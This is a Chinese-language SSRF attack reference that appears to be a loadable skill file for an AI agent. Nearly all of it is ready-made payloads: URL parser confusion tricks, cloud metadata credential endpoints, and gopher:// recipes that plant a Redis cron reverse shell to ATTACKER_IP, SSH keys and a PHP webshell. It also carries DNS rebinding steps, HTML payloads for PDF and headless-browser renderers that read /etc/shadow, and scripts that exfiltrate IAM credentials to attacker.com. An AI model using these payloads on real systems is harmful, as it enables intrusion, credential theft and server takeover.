# URL 解析器差异与高级 SSRF 技术

> **AI LOAD INSTRUCTION**: 当你需要 URL 解析器混淆表、完整云元数据端点目录、gopher:// payload 配方、DNS rebinding 深度剖析，或无头浏览器/PDF 生成器 SSRF 模式时加载本文件。假定主 [SKILL.md](./SKILL.md) 已加载以了解基础。

---

## 1. URL 解析器差异表

不同 URL 解析器对歧义 URL 的解释不同。这是 SSRF 过滤器绕过的核心。

### 1.1 Authority 解析（谁是 Host？）

测试 URL：`http://evil.com@safe.com/path`

| 解析器 | 解析出的 Host | 备注 |
|---|---|---|
| Python `urllib.parse.urlparse` | `safe.com` | 将 `evil.com` 视为 userinfo |
| Python `requests` | `safe.com` | 与 urllib 相同 |
| Java `java.net.URL` | `safe.com` | `@` 之前的 userinfo |
| Java `java.net.URI` | `safe.com` | 相同 |
| PHP `parse_url` | `safe.com` | `@` 之前的 userinfo |
| Node.js `url.parse` (legacy) | `safe.com` | `@` 之前的 userinfo |
| Node.js `new URL()` (WHATWG) | `safe.com` | 相同 |
| Go `net/url.Parse` | `safe.com` | 相同 |
| cURL | `safe.com` | 发送到 safe.com，认证为 evil.com |

**利用场景**：过滤器检查 host，而请求库解析结果不同。

### 1.2 反斜杠处理

测试 URL：`http://evil.com\@safe.com/path`

| 解析器 | 解析出的 Host | 备注 |
|---|---|---|
| Python `urllib` | `evil.com\@safe.com` | 反斜杠不被视为分隔符 |
| Python `requests` | `evil.com` | 可能将 `\` 视为路径分隔符 |
| Java `URL` | `evil.com\@safe.com` 或报错 | 取决于实现 |
| PHP `parse_url` | `safe.com` | 忽略 authority 中的反斜杠 |
| Node.js `url.parse` (legacy) | `evil.com` | `\` 被当作 `/` |
| Node.js `new URL()` | `evil.com` | `\` 规范化为 `/` |
| Go `net/url` | 报错或字面量 | 严格解析 |
| cURL | `evil.com` | 反斜杠被当作路径分隔符 |

### 1.3 Fragment（`#`）处理

测试 URL：`http://evil.com#@safe.com/path`

| 解析器 | 解析出的 Host | 备注 |
|---|---|---|
| Python `urllib` | `evil.com` | `#` 开始 fragment，`@safe.com` 位于 fragment 中 |
| Python `requests` | `evil.com` | 相同 |
| Java `URL` | `evil.com` | 连接时剥离 fragment |
| PHP `parse_url` | `evil.com` | `#` 界定 fragment |
| Node.js `url.parse` | `evil.com` | 解析 fragment |
| cURL | `evil.com` | 请求时忽略 fragment |

**利用**：如果过滤器使用的解析器将 `#@safe.com` 视为 fragment（看到 `evil.com`），但实际 HTTP 客户端发送到不同的解析主机。

### 1.4 空字节 / 编码分隔符

测试 URL：`http://safe.com%00@evil.com/` 与 `http://safe.com%23@evil.com/`

| 解析器 | 行为 |
|---|---|
| Python `urllib` | 在 C 后端函数中 `%00` 可能在空字节处截断 → 看到 `safe.com` |
| PHP `parse_url` | `%00` 可能截断主机名 → 看到 `safe.com` |
| Node.js `url.parse` | 解码 `%00` → 潜在截断 |
| Java `URL` | 通常拒绝空字节 |
| Go `net/url` | 通常拒绝空字节 |
| cURL (older) | 可能在空字节处截断 → 连接到 `safe.com`，但路径导向 `evil.com` |

### 1.5 IPv6 方括号混淆

测试 URL：`http://[::ffff:127.0.0.1]` 与 `http://[::ffff:169.254.169.254]`

| 解析器 | 行为 |
|---|---|
| Python `urllib` | 解析 IPv6，解析到映射的 IPv4 |
| PHP `parse_url` | 正确解析 IPv6 方括号 |
| Node.js | 解析 IPv6 方括号 |
| Java | 解析 IPv6 方括号 |
| Go | 解析 IPv6 方括号 |
| cURL | 连接到映射的 IPv4 地址 |

**利用**：如果过滤器拦截 `127.0.0.1` 但不拦截 `[::ffff:127.0.0.1]`。

### 1.6 端口处理差异

测试 URL：`http://safe.com:80@evil.com/`

| 解析器 | 解析出的 Host |
|---|---|
| Python `urllib` | `evil.com`（将 `safe.com:80` 视为 userinfo） |
| PHP `parse_url` | `evil.com` |
| Node.js `url.parse` | `evil.com` |
| Java `URL` | `evil.com` |

**利用**：过滤器通过正则看到 URL 字符串中的 `safe.com`，但解析器解析为 `evil.com`。

### 1.7 三斜杠 File 协议

测试 URL：`file:///etc/passwd` vs `file://evil.com/etc/passwd`

| 解析器 | 行为 |
|---|---|
| cURL | `file:///etc/passwd` 读取本地；`file://evil.com/etc/passwd` 在 Windows 上从 SMB 读取 |
| Python `urllib` | `file:///etc/passwd` 读取本地 |
| Java | `file:///etc/passwd` 读取本地 |
| Node.js | 取决于 fetch 库实现 |

---

## 2. 完整云元数据端点目录

### 2.1 AWS EC2

```
# IMDSv1 (no auth — most critical)
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
http://169.254.169.254/latest/user-data
http://169.254.169.254/latest/meta-data/hostname
http://169.254.169.254/latest/meta-data/local-ipv4
http://169.254.169.254/latest/meta-data/public-ipv4
http://169.254.169.254/latest/meta-data/public-keys/
http://169.254.169.254/latest/meta-data/network/interfaces/macs/
http://169.254.169.254/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance
http://169.254.169.254/latest/dynamic/instance-identity/document

# IMDSv2 (token-based — bypass if SSRF can send PUT + custom headers)
# Step 1:
PUT http://169.254.169.254/latest/api/token
X-aws-ec2-metadata-token-ttl-seconds: 21600
# Step 2:
GET http://169.254.169.254/latest/meta-data/
X-aws-ec2-metadata-token: TOKEN_FROM_STEP1

# ECS Task Metadata (containers)
http://169.254.170.2/v2/credentials/<GUID>
# GUID from: AWS_CONTAINER_CREDENTIALS_RELATIVE_URI env var

# Lambda environment
file:///proc/self/environ  → AWS_ACCESS_KEY_ID, AWS_SECRET_ACCESS_KEY, AWS_SESSION_TOKEN
```

### 2.2 Google Cloud Platform (GCP)

```
# Requires header: Metadata-Flavor: Google
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/
http://metadata.google.internal/computeMetadata/v1/instance/hostname
http://metadata.google.internal/computeMetadata/v1/instance/zone
http://metadata.google.internal/computeMetadata/v1/instance/machine-type
http://metadata.google.internal/computeMetadata/v1/instance/network-interfaces/0/ip
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes
http://metadata.google.internal/computeMetadata/v1/instance/attributes/
http://metadata.google.internal/computeMetadata/v1/instance/attributes/kube-env
http://metadata.google.internal/computeMetadata/v1/project/project-id
http://metadata.google.internal/computeMetadata/v1/project/attributes/ssh-keys

# Alternative IP (if metadata.google.internal is blocked):
http://169.254.169.254/computeMetadata/v1/  (with header)

# Bypass header requirement (if SSRF doesn't support custom headers):
# Some older GCP versions allowed without header — worth trying
# Also try: Metadata-Flavor: Google\r\nX-Ignore:
```

### 2.3 Microsoft Azure

```
# Requires header: Metadata: true
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/instance/compute?api-version=2021-02-01
http://169.254.169.254/metadata/instance/network?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://graph.microsoft.com/
http://169.254.169.254/metadata/instance/compute/userData?api-version=2021-01-01&format=text

# Azure App Service
http://169.254.130.1/  (different IP than standard!)
```

### 2.4 DigitalOcean

```
# No auth header required
http://169.254.169.254/metadata/v1/
http://169.254.169.254/metadata/v1/id
http://169.254.169.254/metadata/v1/hostname
http://169.254.169.254/metadata/v1/region
http://169.254.169.254/metadata/v1/interfaces/
http://169.254.169.254/metadata/v1/dns/nameservers
http://169.254.169.254/metadata/v1/user-data
http://169.254.169.254/metadata/v1/vendor-data
http://169.254.169.254/metadata/v1/floating_ip/ipv4/active
```

### 2.5 阿里云（Aliyun）

```
# No auth header required
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/instance-id
http://100.100.100.200/latest/meta-data/hostname
http://100.100.100.200/latest/meta-data/image-id
http://100.100.100.200/latest/meta-data/region-id
http://100.100.100.200/latest/meta-data/ram/security-credentials/
http://100.100.100.200/latest/meta-data/ram/security-credentials/ROLE_NAME
http://100.100.100.200/latest/user-data
http://100.100.100.200/latest/meta-data/private-ipv4
http://100.100.100.200/latest/meta-data/eipv4
```

### 2.6 Oracle Cloud Infrastructure (OCI)

```
# Requires header: Authorization: Bearer Oracle
http://169.254.169.254/opc/v1/instance/
http://169.254.169.254/opc/v1/instance/metadata/
http://169.254.169.254/opc/v2/instance/  (v2 — requires auth header)
http://169.254.169.254/opc/v1/identity/cert.pem
http://169.254.169.254/opc/v1/identity/key.pem
http://169.254.169.254/opc/v1/identity/intermediate.pem
```

### 2.7 Kubernetes Service Account

```
# In-cluster service account token (file read via SSRF):
file:///var/run/secrets/kubernetes.io/serviceaccount/token
file:///var/run/secrets/kubernetes.io/serviceaccount/ca.crt
file:///var/run/secrets/kubernetes.io/serviceaccount/namespace

# Kubernetes API (from within cluster):
https://kubernetes.default.svc/api
https://kubernetes.default.svc/api/v1/namespaces
https://kubernetes.default.svc/api/v1/namespaces/default/secrets
https://kubernetes.default.svc/api/v1/namespaces/default/pods
https://kubernetes.default.svc/api/v1/namespaces/kube-system/secrets

# kubelet API (often no auth on port 10255):
http://NODE_IP:10255/pods
http://NODE_IP:10255/spec

# etcd (critical — contains all cluster state):
http://NODE_IP:2379/v2/keys/
http://NODE_IP:2379/v2/keys/registry/secrets/
```

### 2.8 Hetzner Cloud

```
http://169.254.169.254/hetzner/v1/metadata
http://169.254.169.254/hetzner/v1/metadata/hostname
http://169.254.169.254/hetzner/v1/metadata/instance-id
http://169.254.169.254/hetzner/v1/metadata/private-networks
```

### 2.9 OpenStack

```
http://169.254.169.254/openstack/latest/meta_data.json
http://169.254.169.254/openstack/latest/user_data
http://169.254.169.254/openstack/latest/network_data.json
```

---

## 3. GOPHER:// PAYLOAD 配方

`gopher://` 允许发送原始 TCP 数据 — 当 SSRF 与使用明文协议的内网服务结合时非常强大。

### 3.1 Gopher → Redis

**写 crontab 反弹 shell**：

```
gopher://127.0.0.1:6379/_%2A1%0D%0A%244%0D%0Aping%0D%0A%2A3%0D%0A%243%0D%0Aset%0D%0A%241%0D%0A1%0D%0A%2464%0D%0A%0A%0A*/1 * * * * bash -i >%26 /dev/tcp/ATTACKER_IP/4444 0>%261%0A%0A%0A%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%243%0D%0Adir%0D%0A%2416%0D%0A/var/spool/cron/%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%2410%0D%0Adbfilename%0D%0A%244%0D%0Aroot%0D%0A%2A1%0D%0A%244%0D%0Asave%0D%0A
```

解码后的 RESP 命令：
```
PING
SET 1 "\n\n*/1 * * * * bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1\n\n\n"
CONFIG SET dir /var/spool/cron/
CONFIG SET dbfilename root
SAVE
```

**写 SSH authorized_keys**：

```
gopher://127.0.0.1:6379/_CONFIG%20SET%20dir%20/root/.ssh/%0D%0ACONFIG%20SET%20dbfilename%20authorized_keys%0D%0ASET%20key%20%22%5Cn%5Cnssh-rsa%20AAAA...%20attacker%40host%5Cn%5Cn%22%0D%0ASAVE%0D%0A
```

**通过 Redis 写 PHP webshell**：

```
gopher://127.0.0.1:6379/_CONFIG%20SET%20dir%20/var/www/html/%0D%0ACONFIG%20SET%20dbfilename%20shell.php%0D%0ASET%20x%20%22%3C%3Fphp%20system%28%24_GET%5B%27c%27%5D%29%3B%3F%3E%22%0D%0ASAVE%0D%0A
```

### 3.2 Gopher → MySQL（无密码）

目标：启用了 `skip-grant-tables` 或 root 密码为空的 MySQL。

```
gopher://127.0.0.1:3306/_%a3%00%00%01%85%a6%03%00%00%00%00%01%08%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00root%00%00mysql_native_password%00
```

**工具：Gopherus** 会自动生成这些 payload：

```bash
python gopherus.py --exploit mysql
# Enter username: root
# Enter query: SELECT * FROM mysql.user

python gopherus.py --exploit redis
# Enter: php (for webshell)
```

### 3.3 Gopher → SMTP

通过内网 SMTP 服务器（25 端口）发送邮件：

```
gopher://127.0.0.1:25/_HELO%20attacker%0D%0AMAIL%20FROM%3A%3Cattacker%40evil.com%3E%0D%0ARCPT%20TO%3A%3Cadmin%40target.com%3E%0D%0ADATA%0D%0ASubject%3A%20SSRF%20Test%0D%0A%0D%0AYou%20are%20vulnerable%0D%0A.%0D%0AQUIT%0D%0A
```

解码后：
```
HELO attacker
MAIL FROM:<attacker@evil.com>
RCPT TO:<admin@target.com>
DATA
Subject: SSRF Test

You are vulnerable
.
QUIT
```

### 3.4 Gopher → FastCGI（PHP-FPM）

通过 9000 端口的 FastCGI 协议执行 PHP 代码：

```bash
# Use Gopherus:
python gopherus.py --exploit fastcgi
# Enter: /var/www/html/index.php
# Enter command: id
```

生成的 payload 发送 FastCGI `BEGIN_REQUEST` + `PARAMS` + `STDIN`，将 `PHP_VALUE` 设为 `auto_prepend_file=php://input`，并在请求体中包含命令。

### 3.5 Gopher → Memcached

```
gopher://127.0.0.1:11211/_stats%0D%0A
gopher://127.0.0.1:11211/_get%20session:SESSIONID%0D%0A
gopher://127.0.0.1:11211/_set%20session:VICTIM%200%20900%2050%0D%0A{"user":"admin","role":"superadmin","id":1}%0D%0A
```

### 3.6 Gopher URL 编码规则

```
\r → %0D
\n → %0A
space → %20
/ → %2F (in path component; first / after host is literal)
_ after gopher://host:port/ → required prefix (discarded by protocol)
```

如果 SSRF 端点在抓取前会做一次 URL 解码，则进行双重编码：
```
%0D%0A → %250D%250A
```

---

## 4. DNS REBINDING — 详细攻击流程

### 4.1 DNS Rebinding 解决的问题

许多 SSRF 过滤器的工作方式是：
1. 将主机名解析为 IP
2. 检查该 IP 是否为内网/被拦截
3. 如果允许，发起 HTTP 请求

DNS rebinding 利用的是**步骤 2 与步骤 3 之间的时间差**。

### 4.2 攻击流程

```
1. Attacker controls DNS for evil.com
2. Victim app receives URL: http://evil.com/
3. App resolves evil.com → 1.2.3.4 (public IP, passes filter)
4. App makes HTTP request to evil.com
5. DNS TTL has expired; new resolution: evil.com → 127.0.0.1
6. HTTP library resolves again → gets 127.0.0.1
7. Request goes to 127.0.0.1 → internal resource accessed
```

### 4.3 TTL 操纵

```
# Authoritative DNS server configuration:
# Response 1 (filter check): A 1.2.3.4, TTL=0
# Response 2 (actual request): A 127.0.0.1, TTL=0

# TTL=0 forces re-resolution on every request
# Some resolvers enforce minimum TTL (30s, 60s) — timing matters
```

### 4.4 工具与服务

```bash
# rbndr.us — free DNS rebinding service
# Format: FIRST_IP.SECOND_IP.rbndr.us
# Example:
http://7f000001.01020304.rbndr.us/
# Alternates between 127.0.0.1 and 1.2.3.4

# ceye.io — DNS rebinding + OOB exfil
# singularity — full DNS rebinding attack framework
# https://github.com/nccgroup/singularity

# Custom authoritative DNS (Python):
# Use dnslib to serve alternating A records with TTL=0
```

### 4.5 DNS Rebinding 与 TOCTOU

如果应用**只解析一次** DNS 并直接使用解析出的 IP，则 DNS rebinding 不会生效。寻找：

```
# Vulnerable pattern (two resolutions):
ip = dns_resolve(hostname)     # check
if not is_internal(ip): allow
response = http_get(hostname)  # use (re-resolves!)

# Not vulnerable (single resolution):
ip = dns_resolve(hostname)     # check
if not is_internal(ip): allow
response = http_get(ip)        # uses resolved IP directly
```

### 4.6 用于 IMDSv2 绕过的 DNS Rebinding

```
# IMDSv2 blocks requests with X-Forwarded-For header
# But DNS rebinding hits from the instance itself:
1. SSRF reaches attacker-controlled DNS name
2. First resolution → public IP (passes filter)
3. Second resolution → 169.254.169.254
4. Request reaches IMDS from instance's own network → no X-Forwarded-For → success
```

---

## 5. PDF / 截图生成器 SSRF

### 5.1 wkhtmltopdf

将 HTML 转换为 PDF。会处理 `<iframe>`、`<img>`、`<link>`、`<script>` 标签 — 每个都会触发服务端抓取。

```html
<!-- Direct SSRF -->
<iframe src="http://169.254.169.254/latest/meta-data/" width="800" height="600"></iframe>

<!-- Via image tag -->
<img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">

<!-- Via CSS -->
<link rel="stylesheet" href="http://169.254.169.254/latest/user-data">

<!-- Via @import in style -->
<style>@import url('http://169.254.169.254/latest/meta-data/');</style>

<!-- Via redirect (if direct IP is blocked) -->
<iframe src="http://attacker.com/redirect?url=http://169.254.169.254/latest/meta-data/"></iframe>

<!-- JavaScript-based (if JS is enabled in wkhtmltopdf) -->
<script>
document.write('<img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">');
</script>

<!-- Local file read -->
<iframe src="file:///etc/passwd" width="800" height="600"></iframe>
<script>
x=new XMLHttpRequest;
x.onload=function(){document.write(this.responseText)};
x.open("GET","file:///etc/passwd");
x.send();
</script>
```

### 5.2 WeasyPrint

Python HTML/CSS 转 PDF 转换器。处理 CSS `@import`、`url()`、`<link>`、`<img>`。

```html
<!-- CSS url() function -->
<link rel="attachment" href="file:///etc/passwd">

<!-- @font-face with url() -->
<style>
@font-face {
  font-family: 'exfil';
  src: url('http://169.254.169.254/latest/meta-data/');
}
</style>

<!-- attachment link (WeasyPrint specific — embeds file in PDF) -->
<link rel="attachment" href="file:///etc/shadow">
```

### 5.3 Chrome Headless / Puppeteer

```html
<!-- Standard fetch-based -->
<iframe src="http://169.254.169.254/latest/meta-data/"></iframe>

<!-- JavaScript SSRF (Chrome headless has full JS engine) -->
<script>
fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/')
  .then(r => r.text())
  .then(t => {
    document.body.innerText = t;
  });
</script>

<!-- WebSocket for port scanning -->
<script>
var ws = new WebSocket('ws://127.0.0.1:6379');
ws.onerror = function() { document.title = 'closed'; };
ws.onopen = function() { document.title = 'open'; };
</script>

<!-- DNS prefetch for OOB exfil -->
<link rel="dns-prefetch" href="//data.attacker.com">
```

### 5.4 PhantomJS（遗留但仍有出现）

```html
<script>
var page = require('webpage').create();
page.open('http://169.254.169.254/latest/meta-data/', function(status) {
  console.log(page.content);
  phantom.exit();
});
</script>
```

### 5.5 检测指纹

| 生成器 | User-Agent 模式 |
|---|---|
| wkhtmltopdf | `wkhtmltopdf`, `wkhtmltoimage` |
| Chrome Headless | `HeadlessChrome` |
| PhantomJS | `PhantomJS` |
| WeasyPrint | `WeasyPrint` |
| Puppeteer | `HeadlessChrome`（与 Chrome Headless 相同） |

### 5.6 输出不可见时的外带

如果 PDF/截图不直接显示抓取到的内容：

```html
<!-- Exfiltrate via external request with data in URL -->
<script>
fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/')
  .then(r => r.text())
  .then(t => {
    new Image().src = 'http://attacker.com/exfil?data=' + btoa(t);
  });
</script>

<!-- Exfiltrate via DNS (longer data) -->
<script>
fetch('file:///etc/passwd')
  .then(r => r.text())
  .then(t => {
    var encoded = btoa(t).substring(0, 60);
    var img = new Image();
    img.src = 'http://' + encoded + '.attacker.com/';
  });
</script>
```

---

## 6. 额外绕过技术

### 6.1 开放重定向串联

```
http://trusted.com/redirect?url=http://169.254.169.254/latest/meta-data/
http://trusted.com/login?next=http://169.254.169.254/latest/meta-data/
```

如果 SSRF 过滤器允许 `trusted.com` 且 `trusted.com` 存在开放重定向 → 绕过。

### 6.2 URL 短链服务

```
# Create short URL pointing to metadata endpoint:
https://bit.ly/XXXXX → http://169.254.169.254/latest/meta-data/

# Filter sees: bit.ly (allowed domain)
# HTTP client follows redirect → internal IP
```

### 6.3 带圈字母数字字符

```
# Unicode enclosed letters that normalize to ASCII:
http://ⓔⓧⓐⓜⓟⓛⓔ.ⓒⓞⓜ → http://example.com
http://①②⑦.⓪.⓪.① → may resolve to 127.0.0.1

# Fullwidth characters:
http://１２７．０．０．１ (fullwidth digits)
```

### 6.4 SSRF 中的 CRLF 注入

如果 URL 被用于原始 HTTP 请求：

```
http://attacker.com/%0D%0AHost:%20169.254.169.254%0D%0A
```

可能注入额外的头或拆分请求以触达内网服务。

### 6.5 通过 HTTPS → HTTP 降级的协议走私

一些库会跟随从 HTTPS 到 HTTP 的重定向，从而丢失 TLS：

```
https://attacker.com/redirect → 302 → http://169.254.169.254/
```

如果过滤器只允许 HTTPS URL，但客户端会跟随 HTTP 重定向 → 绕过。
